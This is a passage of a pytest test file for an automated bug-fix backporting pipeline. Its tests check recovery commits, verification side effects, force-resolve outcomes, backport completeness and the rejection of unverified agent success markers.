    subject = _git_4b(tmp_path, "log", "-1", "--format=%s")
    assert "fixup: build/test recovery" in subject
    assert "pre-verification" in subject
    assert "fixed by 4b" in _git_4b(tmp_path, "show", "HEAD:src.c")
    # The result markers are session plumbing, never part of the backport.
    tree = _git_4b(tmp_path, "ls-tree", "-r", "--name-only", "HEAD")
    assert "run_and_fix_success.txt" not in tree
    assert _git_4b(tmp_path, "status", "--porcelain") == ""


def test_phase_4b_success_excludes_verification_dirt(tmp_path):
    """Success path: a passing verification that dirties the tree (centpkg
    prep re-unpacks and re-patches) must not leak into the deliverable.

    The agent's work is committed at the pre-verification boundary; the
    verification's own side effects are discarded when it finishes.
    """
    from auto_bug_fix.run_bug_fix import (
        _export_candidate_patch_bytes,
        phase_4b_run_and_fix,
    )

    config, claude_cfg, state = _phase_4b_fixtures(tmp_path)
    head_before = _git_4b(tmp_path, "rev-parse", "HEAD")
    # A tracked file for the verification to dirty, like a dist-git spec.
    (tmp_path / "Makefile").write_text("all:\n")
    _git_4b(tmp_path, "add", "Makefile")
    _git_4b(tmp_path, "commit", "-m", "add Makefile")
    # Pre-existing untracked pipeline evidence (Phase 0/0.5 writes these
    # into the repo). The discard must not sweep them away.
    (tmp_path / "semantic_triage.json").write_text("{}")
    # The REAL verify runs this build command: it passes but dirties a
    # tracked file and drops untracked build output, like centpkg prep.
    config.build_command = (
        'sh -c \'echo "# prep dirt" >> Makefile; '
        "mkdir -p build; echo dirt > build/artifact.o'"
    )
    config.test_command = "true"

    async def session(cfg, steps):
        (tmp_path / "src.c").write_text("int a = 2; /* fixed by 4b */\n")
        (tmp_path / "run_and_fix_success.txt").write_text("SUCCESS\nRetries: 1/3\n")
        return []

    with patch("auto_bug_fix.run_bug_fix._agent_run", new=session):
        phase_4b_run_and_fix(config, claude_cfg, state, None)  # must not raise

    # The agent's fix is committed; the verification dirt is gone.
    assert "fixed by 4b" in _git_4b(tmp_path, "show", "HEAD:src.c")
    assert "prep dirt" not in _git_4b(tmp_path, "show", "HEAD:Makefile")
    assert _git_4b(tmp_path, "status", "--porcelain").strip() == (
        "?? semantic_triage.json"
    )
    assert not (tmp_path / "build").exists()
    # And the Phase 5 deliverable carries the fix without the dirt.
    config.frozen_target_sha = head_before
    patch_bytes = _export_candidate_patch_bytes(config)
    assert b"fixed by 4b" in patch_bytes
    assert b"prep dirt" not in patch_bytes
    assert b"artifact.o" not in patch_bytes


def test_commit_recovery_edits_artifact_only_dirt_returns_false(tmp_path):
    """Untracked pipeline artifacts alone must not be reported as a recovery commit."""
    from auto_bug_fix.bug_fix_prompts import SEMANTIC_TRIAGE_FILE
    from auto_bug_fix.run_bug_fix import _commit_recovery_edits

    config, _, _ = _phase_4b_fixtures(tmp_path)
    (tmp_path / SEMANTIC_TRIAGE_FILE).write_text("{}")
    head_before = _git_4b(tmp_path, "rev-parse", "HEAD")
    assert _commit_recovery_edits(config, "Phase 4b") is False
    assert _git_4b(tmp_path, "rev-parse", "HEAD") == head_before


def test_phase_4_5_fixup_commit_does_not_degrade_verdict(tmp_path):
    """A recovery fixup must not turn the equivalence verdict into 'unmatched'."""
    from auto_bug_fix.run_bug_fix import phase_4_5_semantic_equivalence

    config, _, state = _phase_4b_fixtures(tmp_path)
    base_sha = _git_4b(tmp_path, "rev-parse", "HEAD")
    # The fix on the source side.
    (tmp_path / "src.c").write_text("int a = 2;\n")
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "fix: bump a")
    fix_sha = _git_4b(tmp_path, "rev-parse", "HEAD")
    # The backport: same change ported, then a recovery fixup on top.
    _git_4b(tmp_path, "checkout", "-q", "-b", "target", base_sha)
    (tmp_path / "src.c").write_text("int a = 2;\n")
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "Port fix")
    (tmp_path / "extra.c").write_text("int b = 3;\n")
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "fixup: build/test recovery")
    config.source_fix_commit = fix_sha
    config.target_branch = base_sha
    verdict = phase_4_5_semantic_equivalence(config, state)
    assert (
        verdict != "unmatched"
    ), "squashed comparison must see content, not commit count"


def test_phase_4b_stale_success_file_is_ignored(tmp_path):
    """A marker left by an earlier 4b invocation must not vouch for this one."""
    from auto_bug_fix.run_bug_fix import phase_4b_run_and_fix

    config, claude_cfg, state = _phase_4b_fixtures(tmp_path)
    (tmp_path / "run_and_fix_success.txt").write_text("SUCCESS from a previous run\n")
    with patch("auto_bug_fix.run_bug_fix._agent_run", new=_fake_claude_run):
        try:
            phase_4b_run_and_fix(config, claude_cfg, state, None)
            raise AssertionError(
                "expected PipelineEscalation despite the stale success file"
            )
        except PipelineEscalation as exc:
            assert "without writing a result file" in str(exc)


def test_phase_4b_missing_result_file_escalates(tmp_path):
    """A session that ends without writing either marker must not count as success."""
    from auto_bug_fix.run_bug_fix import phase_4b_run_and_fix

    config, claude_cfg, state = _phase_4b_fixtures(tmp_path)
    with patch("auto_bug_fix.run_bug_fix._agent_run", new=_fake_claude_run):
        try:
            phase_4b_run_and_fix(config, claude_cfg, state, None)
            raise AssertionError(
                "expected PipelineEscalation when no result file is written"
            )
        except PipelineEscalation as exc:
            assert "without writing a result file" in str(exc)


# ---------- Force-resolve success boundary (unverified) ----------


def test_force_resolved_without_commands_is_unverified():
    from auto_bug_fix.run_bug_fix import _force_resolve_outcome

    config = _make_config(build_command="", test_command="")
    state = PipelineState()
    state.force_resolved = True
    state.force_resolved_with_theirs = True
    state.force_resolved_reason = "resolution failed (RuntimeError: boom)"
    outcome, detail = _force_resolve_outcome(config, state, "success", "")
    assert outcome == "unverified"
    assert "force-resolved with --theirs" in detail
    assert "no build/test commands" in detail


def test_force_resolved_after_clean_reapply_uses_neutral_wording():
    from auto_bug_fix.run_bug_fix import _force_resolve_outcome

    config = _make_config(build_command="", test_command="")
    state = PipelineState()
    state.force_resolved = True
    state.force_resolved_with_theirs = False
    state.force_resolved_reason = "resolution failed (RuntimeError: boom)"
    outcome, detail = _force_resolve_outcome(config, state, "success", "")
    assert outcome == "unverified"
    assert "--theirs" not in detail
    assert "re-applied after resolution failed" in detail


def test_force_resolved_preserves_partial_success_detail():
    from auto_bug_fix.run_bug_fix import _force_resolve_outcome

    config = _make_config(build_command="", test_command="")
    state = PipelineState()
    state.force_resolved = True
    state.force_resolved_with_theirs = True
    state.force_resolved_reason = "resolution failed (RuntimeError: boom)"
    outcome, detail = _force_resolve_outcome(
        config, state, "partial_success", "2/3 of the fix's files were dropped"
    )
    assert outcome == "unverified"
    assert "force-resolved with --theirs" in detail
    assert "2/3 of the fix's files were dropped" in detail


def test_force_resolved_with_build_command_keeps_verified_outcome():
    from auto_bug_fix.run_bug_fix import _force_resolve_outcome

    config = _make_config(build_command="make", test_command="")
    state = PipelineState()
    state.force_resolved = True
    outcome, detail = _force_resolve_outcome(config, state, "success", "")
    assert outcome == "success"
    assert detail == ""


def test_empty_commands_without_force_resolve_stay_success():
    from auto_bug_fix.run_bug_fix import _force_resolve_outcome

    config = _make_config(build_command="", test_command="")
    state = PipelineState()
    outcome, detail = _force_resolve_outcome(config, state, "success", "")
    assert outcome == "success"
    assert detail == ""


# ---------- Force-resolve pipeline boundary ----------


def _run_force_resolve_pipeline(
    tmp_path,
    monkeypatch,
    *,
    verify_fails_once=False,
    completeness=("success", ""),
):
    """Drive run_pipeline through a resolution failure with no build/test commands.

    Every earlier phase and the git side effects are stubbed; the code under
    test is the force-resolve except branch, the Phase 4 gate, and the Phase 5
    outcome boundary.
    """
    import subprocess

    from auto_bug_fix import run_bug_fix as rbf

    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(["git", "init", "-q", "-b", "main"], cwd=repo, check=True)
    (repo / "f.c").write_text("int f;\n")
    subprocess.run(
        ["git", "-C", str(repo), "add", "."], check=True, capture_output=True
    )
    subprocess.run(
        [
            "git",
            "-C",
            str(repo),
            "-c",
            "user.name=Test",
            "-c",
            "user.email=test@example.com",
            "commit",
            "-q",
            "-m",
            "base",
        ],
        check=True,
        capture_output=True,
    )
    output_dir = tmp_path / "run"
    output_dir.mkdir()
    calls = {"4a": 0, "4b": 0, "verify": 0}

    def fake_triage(config, claude_config, state):
        state.seed = ["f.c"]
        state.allowed_modules = ["f.c"]
        return {"forward_patch_id": "not_found", "ancestry": "seed_files_only"}

    def fake_semantic_triage(config, claude_config, state, tracker):
        state.triage_assessment = {}
        return {}

    def fake_baseline(config, claude_config, state, **kwargs):
        return None

    def fake_resolve(config, claude_config, state, tracker, **kwargs):
        raise RuntimeError("resolution blew up")

    def fake_verify(config, state):
        calls["verify"] += 1
        if verify_fails_once and calls["verify"] == 1:
            raise PipelineEscalation("initial verify failed")
        return True

    def fake_4a(config, claude_config, state, tracker, fix_diff):
        calls["4a"] += 1

    def fake_4b(config, claude_config, state, tracker, extra_verification=None):
        calls["4b"] += 1

    monkeypatch.setattr(rbf, "phase_0_triage", fake_triage)
    monkeypatch.setattr(rbf, "phase_0_5_semantic_triage", fake_semantic_triage)
    monkeypatch.setattr(rbf, "phase_1_baseline_and_red", fake_baseline)
    monkeypatch.setattr(rbf, "cherry_pick_and_resolve", fake_resolve)
    monkeypatch.setattr(rbf, "git_status_porcelain", lambda path: "")
    monkeypatch.setattr(rbf, "git_reset_hard", lambda *a, **k: None)
    monkeypatch.setattr(rbf, "git_cherry_pick", lambda *a, **k: None)
    monkeypatch.setattr(rbf, "git_commit", lambda *a, **k: None)
    monkeypatch.setattr(rbf, "_compute_fix_diff", lambda config: "")
    monkeypatch.setattr(rbf, "phase_4_verify", fake_verify)
    monkeypatch.setattr(rbf, "phase_4a_build_recovery", fake_4a)
    monkeypatch.setattr(rbf, "phase_4b_run_and_fix", fake_4b)
    monkeypatch.setattr(
        rbf, "_backport_completeness", lambda config, state: completeness
    )
    monkeypatch.setattr(
        rbf, "phase_4_5_semantic_equivalence", lambda config, state: "identical"
    )
    monkeypatch.setattr(rbf, "_squashed_backport_range", lambda config, state: None)
    monkeypatch.setattr(rbf, "run_range_diff", lambda *a, **k: "")
    monkeypatch.setattr(rbf, "git_format_patch_bytes", lambda *a, **k: b"patch")
    # _force_resolve_for_phase_4b (frozen-baseline PR) reads real git state
    # via git_status_porcelain_all/_stage_agent_work, not the git_commit /
    # git_status_porcelain no-ops above -- so no real commit lands in this
    # stubbed repo. Stub the Phase 5 deliverable check the same way
    # git_format_patch_bytes already is, so this helper keeps testing the
    # outcome/gate-recording logic rather than real git mechanics.
    monkeypatch.setattr(rbf, "_changed_files_since", lambda *a, **k: ["f.c"])

    config = _make_config(
        repo_path=str(repo),
        build_dir=str(repo),
        target_branch="main",
        build_command="",
        test_command="",
        auto_discover_tests=False,
        evidence_checks=False,
    )
    dossier, tracker = rbf.run_pipeline(
        config, _make_claude_config(), output_dir=str(output_dir)
    )
    gates = {phase.phase: phase.gate_decisions for phase in tracker._run.phases}
    return calls, gates, dossier, tracker


def test_force_resolve_pipeline_skips_4b_and_records_unverified(tmp_path, monkeypatch):
    calls, gates, dossier, tracker = _run_force_resolve_pipeline(tmp_path, monkeypatch)

    assert tracker.outcome == "unverified"
    assert calls["4b"] == 0
    assert gates["Phase 4 — Verify"]["verify"] == "unverified"
    assert gates["Phase 5 — Completeness check"]["completeness"] == "unverified"
    labels = [item.label for item in dossier.items]
    assert "Run-and-fix loop skipped — result unverified" in labels
    assert "Verification unavailable" in labels
    assert "Unverified force-resolved port" in labels


def test_force_resolve_pipeline_post_recovery_gate_is_unverified(tmp_path, monkeypatch):
    calls, gates, _, tracker = _run_force_resolve_pipeline(
        tmp_path, monkeypatch, verify_fails_once=True
    )

    assert tracker.outcome == "unverified"
    assert calls["4a"] == 1
    assert calls["4b"] == 0
    assert gates["Phase 4 — Verify (post-recovery)"]["verify"] == "unverified"
    assert gates["Phase 5 — Completeness check"]["completeness"] == "unverified"


def test_force_resolve_pipeline_keeps_partial_evidence(tmp_path, monkeypatch):
    _, _, dossier, tracker = _run_force_resolve_pipeline(
        tmp_path,
        monkeypatch,
        completeness=("partial_success", "2/3 of the fix's files were dropped"),
    )

    assert tracker.outcome == "unverified"
    item = next(
        item for item in dossier.items if item.label == "Unverified force-resolved port"
    )
    assert "no build/test commands" in item.content
    assert "2/3 of the fix's files were dropped" in item.content


# ---------- Backport completeness (partial_success, non-bugfix only) ----------


def test_completeness_bugfix_commits_never_downgrade(tmp_path):
    """The check must fire ONLY for non-bugfix commits."""
    from auto_bug_fix.run_bug_fix import _backport_completeness

    config, _, state = _phase_4b_fixtures(tmp_path)
    state.triage_assessment = {"commit_type": "bugfix", "files_to_skip": ["src.c"]}
    state.failed_prerequisites = ["some_symbol"]
    state.skipped_prerequisites = ["skipped_symbol"]
    outcome, detail = _backport_completeness(config, state)
    assert outcome == "success"
    assert detail == ""


def test_completeness_unknown_commit_type_stays_success(tmp_path):
    from auto_bug_fix.run_bug_fix import _backport_completeness

    config, _, state = _phase_4b_fixtures(tmp_path)
    state.triage_assessment = {}
    state.failed_prerequisites = ["some_symbol"]
    assert _backport_completeness(config, state)[0] == "success"


def test_completeness_failed_prereq_downgrades_feature_port(tmp_path):
    from auto_bug_fix.run_bug_fix import _backport_completeness

    config, _, state = _phase_4b_fixtures(tmp_path)
    config.source_fix_commit = _git_4b(tmp_path, "rev-parse", "HEAD")
    state.triage_assessment = {"commit_type": "api-change"}
    state.failed_prerequisites = ["missing_infra_symbol"]
    outcome, detail = _backport_completeness(config, state)
    assert outcome == "partial_success"
    assert "missing_infra_symbol" in detail


def test_completeness_skipped_prereq_downgrades_feature_port(tmp_path):
    from auto_bug_fix.run_bug_fix import _backport_completeness

    config, _, state = _phase_4b_fixtures(tmp_path)
    config.source_fix_commit = _git_4b(tmp_path, "rev-parse", "HEAD")
    state.triage_assessment = {"commit_type": "api-change"}
    state.skipped_prerequisites = ["overflow_symbol"]
    outcome, detail = _backport_completeness(config, state)
    assert outcome == "partial_success"
    assert "depth cap" in detail
    assert "overflow_symbol" in detail


def _completeness_repo(tmp_path):
    """Source fix touching a.c+b.c; backport branch carries only a.c."""
    config, _, state = _phase_4b_fixtures(tmp_path)
    base_sha = _git_4b(tmp_path, "rev-parse", "HEAD")
    (tmp_path / "a.c").write_text("int a;\n")
    (tmp_path / "b.c").write_text("int b;\n")
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "feat: add a and b")
    fix_sha = _git_4b(tmp_path, "rev-parse", "HEAD")
    _git_4b(tmp_path, "checkout", "-q", "-b", "target", base_sha)
    (tmp_path / "a.c").write_text("int a;\n")
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "Port fix (b.c skipped)")
    config.source_fix_commit = fix_sha
    config.target_branch = base_sha
    state.triage_assessment = {"commit_type": "feature", "files_to_skip": ["b.c"]}
    return config, state


def test_completeness_dropped_files_downgrade_feature_port(tmp_path):
    from auto_bug_fix.run_bug_fix import _backport_completeness

    config, state = _completeness_repo(tmp_path)
    outcome, detail = _backport_completeness(config, state)
    assert outcome == "partial_success"
    assert "b.c" in detail


def test_completeness_regenerated_skip_file_counts_as_ported(tmp_path):
    """A skipped file recovered by regeneration is not a drop."""
    from auto_bug_fix.run_bug_fix import _backport_completeness

    config, state = _completeness_repo(tmp_path)
    (tmp_path / "b.c").write_text("int b;\n")
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "Regenerate files")
    outcome, _ = _backport_completeness(config, state)
    assert outcome == "success"


@patch("auto_bug_fix.run_bug_fix.run_pipeline")
def test_run_targets_preserves_unverified_branch(mock_pipeline, tmp_path):
    """An unverified port is exactly what a human needs to inspect."""
    source = tmp_path / "source"
    source.mkdir()
    subprocess.run(["git", "init", "-q", "-b", "main"], cwd=source, check=True)
    (source / "f.c").write_text("int f;\n")
    subprocess.run(["git", "-C", str(source), "add", "."], check=True)
    subprocess.run(
        [
            "git",
            "-C",
            str(source),
            "-c",
            "user.name=Test",
            "-c",
            "user.email=test@example.com",
            "commit",
            "-q",
            "-m",
            "base",
        ],
        check=True,
    )

    def pipeline_side_effect(config, claude_config, output_dir):
        _make_tracker_json(output_dir, config.issue_id)
        return _make_dossier(config.issue_id), MagicMock(outcome="unverified")

    mock_pipeline.side_effect = pipeline_side_effect
    parent_run_dir = tmp_path / "runs"
    parent_run_dir.mkdir()
    base_config = BugFixConfig(
        **{**_BASE_CFG, "repo_path": str(source), "build_dir": str(source)}
    )

    results = run_targets(
        [TargetSpec(branch="main")],
        base_config,
        MagicMock(),
        source_path=str(source),
        workdir=str(tmp_path / "worktrees"),
        parent_run_dir=str(parent_run_dir),
        build_subdir="",
    )

    assert results[0].outcome == "unverified"
    preserved = subprocess.run(
        ["git", "-C", str(source), "rev-parse", "--verify", "amalgamator/test-1"],
        capture_output=True,
        text=True,
    )
    assert preserved.returncode == 0, preserved.stderr


@patch("auto_bug_fix.run_bug_fix.cleanup_worktree")
@patch("auto_bug_fix.run_bug_fix.create_fresh_worktree")
@patch("auto_bug_fix.run_bug_fix.run_pipeline")
def test_run_targets_propagates_partial_success(
    mock_pipeline, mock_wt_add, mock_cleanup, tmp_path
):
    """A tracker-downgraded outcome must reach TargetResult (and the exit code)."""
    base_config = BugFixConfig(**_BASE_CFG)

    def pipeline_side_effect(config, claude_config, output_dir):
        _make_tracker_json(output_dir, config.issue_id, cost_usd=1.00)
        return _make_dossier(config.issue_id), MagicMock(outcome="partial_success")

    mock_pipeline.side_effect = pipeline_side_effect
    mock_wt_add.return_value = None

    targets = [TargetSpec(branch="release-1.34")]
    parent_run_dir = str(tmp_path / "runs" / "partial")
    os.makedirs(parent_run_dir, exist_ok=True)

    results = run_targets(
        targets,
        base_config,
        MagicMock(),
        source_path="/tmp/source",
        workdir=str(tmp_path / "workdir"),
        parent_run_dir=parent_run_dir,
        build_subdir="",
    )
    assert len(results) == 1
    assert results[0].outcome == "partial_success"


def test_completeness_uses_seed_for_merge_commit_fixes(tmp_path):
    """Merge-commit fixes have empty `git show --name-only`; state.seed must win."""
    from auto_bug_fix.run_bug_fix import _backport_completeness

    config, state = _completeness_repo(tmp_path)
    state.seed = ["a.c", "b.c"]
    config.source_fix_commit = "0" * 40  # unresolvable — git show yields nothing
    outcome, detail = _backport_completeness(config, state)
    assert outcome == "partial_success"
    assert "b.c" in detail


def test_completeness_sloppy_bugfix_label_never_downgrades(tmp_path):
    from auto_bug_fix.run_bug_fix import _backport_completeness

    config, state = _completeness_repo(tmp_path)
    state.triage_assessment["commit_type"] = " Bug Fix "
    state.failed_prerequisites = ["sym"]
    assert _backport_completeness(config, state)[0] == "success"


def test_squashed_backport_range_is_cached(tmp_path):
    """commit-tree embeds a timestamp, so both callers must reuse one object."""
    from auto_bug_fix.run_bug_fix import _squashed_backport_range

    config, state = _completeness_repo(tmp_path)
    first = _squashed_backport_range(config, state)
    assert first and state.squashed_backport_range == first
    second = _squashed_backport_range(config, state)
    assert second == first
    # Exactly one synthetic commit object was created for the two calls.
    dangling = _git_4b(tmp_path, "fsck", "--dangling")
    assert dangling.count("dangling commit") == 1


# --- review findings: recovery commits, 4b extended verification, relatedness ---


def test_commit_recovery_edits_escalates_when_the_commit_does_not_land(tmp_path):
    """Real edits that fail to commit must never pass as success.

    The deliverables (candidate patch, preserved branch, range-diff) are all
    commit-based, so a verified working tree whose edits never reached a commit
    is exactly the silent-drop this helper exists to prevent.
    """
    from auto_bug_fix.run_bug_fix import PipelineEscalation, _commit_recovery_edits

    config, _, _ = _phase_4b_fixtures(tmp_path)
    (tmp_path / "recovery.c").write_text("int fixed = 1;\n")
    # A pre-commit hook that always fails stands in for any reason the commit
    # cannot land (hooks, index lock, bad identity).
    hooks = tmp_path / ".git" / "hooks"
    hooks.mkdir(parents=True, exist_ok=True)
    hook = hooks / "pre-commit"
    hook.write_text("#!/bin/sh\nexit 1\n")
    hook.chmod(0o755)
    head_before = _git_4b(tmp_path, "rev-parse", "HEAD")
    with pytest.raises(PipelineEscalation, match="could not be committed"):
        _commit_recovery_edits(config, "Phase 4a")
    assert _git_4b(tmp_path, "rev-parse", "HEAD") == head_before


def test_commit_recovery_edits_still_tolerates_artifact_only_dirt(tmp_path):
    """git_commit unstages pipeline artifacts, so they may legitimately remain."""
    from auto_bug_fix.bug_fix_prompts import SEMANTIC_TRIAGE_FILE
    from auto_bug_fix.run_bug_fix import _commit_recovery_edits

    config, _, _ = _phase_4b_fixtures(tmp_path)
    (tmp_path / SEMANTIC_TRIAGE_FILE).write_text("{}")
    assert _commit_recovery_edits(config, "Phase 4b") is False


def test_phase_4b_success_rejected_while_escalating_command_fails(tmp_path):
    """4b only has to satisfy build+test, so its marker cannot stand alone.

    The command whose failure caused the escalation is re-run; a success marker
    written while it still fails must not clear the gate.
    """
    from auto_bug_fix.run_bug_fix import PipelineEscalation, phase_4b_run_and_fix

    config, claude_cfg, state = _phase_4b_fixtures(tmp_path)
    fake = _marker_writing_claude_run(tmp_path / "run_and_fix_success.txt")
    with (
        patch("auto_bug_fix.run_bug_fix._agent_run", new=fake),
        pytest.raises(PipelineEscalation, match="extended verification still"),
    ):
        phase_4b_run_and_fix(
            config, claude_cfg, state, None, extra_verification=["exit 1"]
        )


def test_phase_4b_success_accepted_when_escalating_command_passes(tmp_path):
    from auto_bug_fix.run_bug_fix import phase_4b_run_and_fix

    config, claude_cfg, state = _phase_4b_fixtures(tmp_path)
    fake = _marker_writing_claude_run(tmp_path / "run_and_fix_success.txt")
    with patch("auto_bug_fix.run_bug_fix._agent_run", new=fake):
        phase_4b_run_and_fix(
            config, claude_cfg, state, None, extra_verification=["true"]
        )  # must not raise


def test_phase_4b_names_the_escalating_commands_to_the_agent(tmp_path):
    """The agent cannot fix what it is not told about."""
    from auto_bug_fix.run_bug_fix import phase_4b_run_and_fix

    config, claude_cfg, state = _phase_4b_fixtures(tmp_path)
    seen = {}

    async def _capture(cfg, steps, *a, **kw):
        seen["prompt"] = steps[0].prompt
        (tmp_path / "run_and_fix_success.txt").write_text("SUCCESS\n")
        return []

    with patch("auto_bug_fix.run_bug_fix._agent_run", new=_capture):
        phase_4b_run_and_fix(
            config,
            claude_cfg,
            state,
            None,
            extra_verification=["echo golangci-lint-stand-in"],
        )
    assert "echo golangci-lint-stand-in" in seen["prompt"]


def test_unrelated_backport_is_not_reported_as_adapted(tmp_path):
    """Forced pairing makes range-diff pair anything; relatedness must catch it."""
    from auto_bug_fix.run_bug_fix import phase_4_5_semantic_equivalence

    config, _, state = _phase_4b_fixtures(tmp_path)
    base_sha = _git_4b(tmp_path, "rev-parse", "HEAD")
    (tmp_path / "src.c").write_text("int a = 2;\n")
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "fix: bump a")
    fix_sha = _git_4b(tmp_path, "rev-parse", "HEAD")
    # A "backport" touching nothing the fix touched.
    _git_4b(tmp_path, "checkout", "-q", "-b", "target", base_sha)
    (tmp_path / "unrelated.md").write_text("docs, nothing to do with the fix\n")
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "unrelated work")
    config.source_fix_commit = fix_sha
    config.target_branch = base_sha
    assert phase_4_5_semantic_equivalence(config, state) == "unmatched"


# --- review round 2: 4b build/test gate, non-UTF-8 diffs, content relatedness ---


def test_phase_4b_success_rejected_when_build_still_fails(tmp_path):
    """A success marker is the agent's self-report, not evidence.

    On the cherry-pick-failure and verify-failure paths extra_verification is
    empty, so without a deterministic re-run the basic build/test gate would
    rest entirely on the marker.
    """
    from auto_bug_fix.run_bug_fix import PipelineEscalation, phase_4b_run_and_fix

    config, claude_cfg, state = _phase_4b_fixtures(tmp_path)
    config.build_command = "exit 1"
    fake = _marker_writing_claude_run(tmp_path / "run_and_fix_success.txt")
    with (
        patch("auto_bug_fix.run_bug_fix._agent_run", new=fake),
        pytest.raises(PipelineEscalation, match="build/test still fails"),
    ):
        phase_4b_run_and_fix(config, claude_cfg, state, None)


def test_phase_4b_success_accepted_when_build_passes(tmp_path):
    from auto_bug_fix.run_bug_fix import phase_4b_run_and_fix

    config, claude_cfg, state = _phase_4b_fixtures(tmp_path)
    config.build_command = "true"
    config.test_command = "true"
    fake = _marker_writing_claude_run(tmp_path / "run_and_fix_success.txt")
    with patch("auto_bug_fix.run_bug_fix._agent_run", new=fake):
        phase_4b_run_and_fix(config, claude_cfg, state, None)  # must not raise


LATIN1_FIX_SOURCE = b"/* Copyright Bj\xf8rn Hansen */\nint a = %d;\n"


def _latin1_fix_repo(tmp_path):
    """A repo whose fix commit changes a file that is not valid UTF-8."""
    _git_4b(tmp_path, "init", "-b", "main")
    _git_4b(tmp_path, "config", "user.name", "t")
    _git_4b(tmp_path, "config", "user.email", "t@t")
    (tmp_path / "legacy.c").write_bytes(LATIN1_FIX_SOURCE % 1)
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "base")
    (tmp_path / "legacy.c").write_bytes(LATIN1_FIX_SOURCE % 2)
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "fix")
    return _git_4b(tmp_path, "rev-parse", "HEAD")


def test_compute_fix_diff_survives_non_utf8_content(tmp_path):
    """Prompt text must degrade, not abort the run, on latin-1 sources."""
    from auto_bug_fix.run_bug_fix import _compute_fix_diff

    sha = _latin1_fix_repo(tmp_path)
    config = BugFixConfig(
        repo_path=str(tmp_path),
        build_dir=str(tmp_path),
        source_branch="main",
        target_branch="main",
        source_fix_commit=sha,
        bug_description="b",
        issue_id="i",
    )
    assert "int a = 2" in _compute_fix_diff(config)


def test_compute_fix_diff_chunked_survives_non_utf8_content(tmp_path):
    """The chunked path (for_files) takes a different branch — same exposure."""
    from auto_bug_fix.run_bug_fix import _compute_fix_diff

    sha = _latin1_fix_repo(tmp_path)
    config = BugFixConfig(
        repo_path=str(tmp_path),
        build_dir=str(tmp_path),
        source_branch="main",
        target_branch="main",
        source_fix_commit=sha,
        bug_description="b",
        issue_id="i",
    )
    _compute_fix_diff(config, for_files=["legacy.c"])  # must not raise


def test_same_file_unrelated_change_is_not_reported_as_adapted(tmp_path):
    """Sharing a filename is not sharing content.

    A backport that touches the right file but rewords a comment beside the
    untouched bug would pass a file-set test; it must not.
    """
    from auto_bug_fix.run_bug_fix import phase_4_5_semantic_equivalence

    config, _, state = _phase_4b_fixtures(tmp_path)
    (tmp_path / "src.c").write_text(
        "/* header */\nint compute(void) {\n  return check_bounds();\n}\n"
    )
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "seed src.c")
    base_sha = _git_4b(tmp_path, "rev-parse", "HEAD")
    # The real fix changes the code.
    (tmp_path / "src.c").write_text(
        "/* header */\nint compute(void) {\n  return safe_check_bounds();\n}\n"
    )
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "fix: harden bounds check")
    fix_sha = _git_4b(tmp_path, "rev-parse", "HEAD")
    # The "backport" touches the same file, but only an unrelated comment.
    _git_4b(tmp_path, "checkout", "-q", "-b", "target", base_sha)
    (tmp_path / "src.c").write_text(
        "/* header, reworded entirely */\nint compute(void) {\n  return check_bounds();\n}\n"
    )
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "docs: reword comment")
    config.source_fix_commit = fix_sha
    config.target_branch = base_sha
    assert phase_4_5_semantic_equivalence(config, state) == "unmatched"


def test_faithful_port_of_the_same_lines_stays_matched(tmp_path):
    """The content check must not fire on a genuine port."""
    from auto_bug_fix.run_bug_fix import phase_4_5_semantic_equivalence

    config, _, state = _phase_4b_fixtures(tmp_path)
    (tmp_path / "src.c").write_text(
        "int compute(void) {\n  return check_bounds();\n}\n"
    )
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "seed")
    base_sha = _git_4b(tmp_path, "rev-parse", "HEAD")
    (tmp_path / "src.c").write_text(
        "int compute(void) {\n  return safe_check_bounds();\n}\n"
    )
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "fix")
    fix_sha = _git_4b(tmp_path, "rev-parse", "HEAD")
    _git_4b(tmp_path, "checkout", "-q", "-b", "target", base_sha)
    (tmp_path / "src.c").write_text(
        "int compute(void) {\n  return safe_check_bounds();\n}\n"
    )
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "Port fix")
    # ...plus a recovery fixup, as a real run would have.
    (tmp_path / "extra.c").write_text("int b = 3;\n")
    _git_4b(tmp_path, "add", ".")
    _git_4b(tmp_path, "commit", "-m", "fixup: recovery")
    config.source_fix_commit = fix_sha
    config.target_branch = base_sha
    assert phase_4_5_semantic_equivalence(config, state) != "unmatched"


def test_phase_4b_uses_the_configured_model(tmp_path):
    """The config value must reach the agent session, not just the dataclass."""
    from auto_bug_fix.run_bug_fix import phase_4b_run_and_fix

    config, claude_cfg, state = _phase_4b_fixtures(tmp_path)
    config.phase_4b_model = "claude-opus-5"
    seen = {}

    async def _capture(cfg, steps, *a, **kw):
        seen["model"] = cfg.model
        (tmp_path / "run_and_fix_success.txt").write_text("SUCCESS\n")
        return []

    with patch("auto_bug_fix.run_bug_fix._agent_run", new=_capture):
        phase_4b_run_and_fix(config, claude_cfg, state, None)
    assert seen["model"] == "claude-opus-5"


def test_phase_4b_model_defaults_to_pipeline_model(tmp_path):
    """Unconfigured, 4b uses the pipeline model (no implicit escalation)."""
    from auto_bug_fix.run_bug_fix import phase_4b_run_and_fix

    config, claude_cfg, state = _phase_4b_fixtures(tmp_path)
    claude_cfg.model = "claude-sonnet-4-6"
    seen = {}

    async def _capture(cfg, steps, *a, **kw):
        seen["model"] = cfg.model
        (tmp_path / "run_and_fix_success.txt").write_text("SUCCESS\n")
        return []

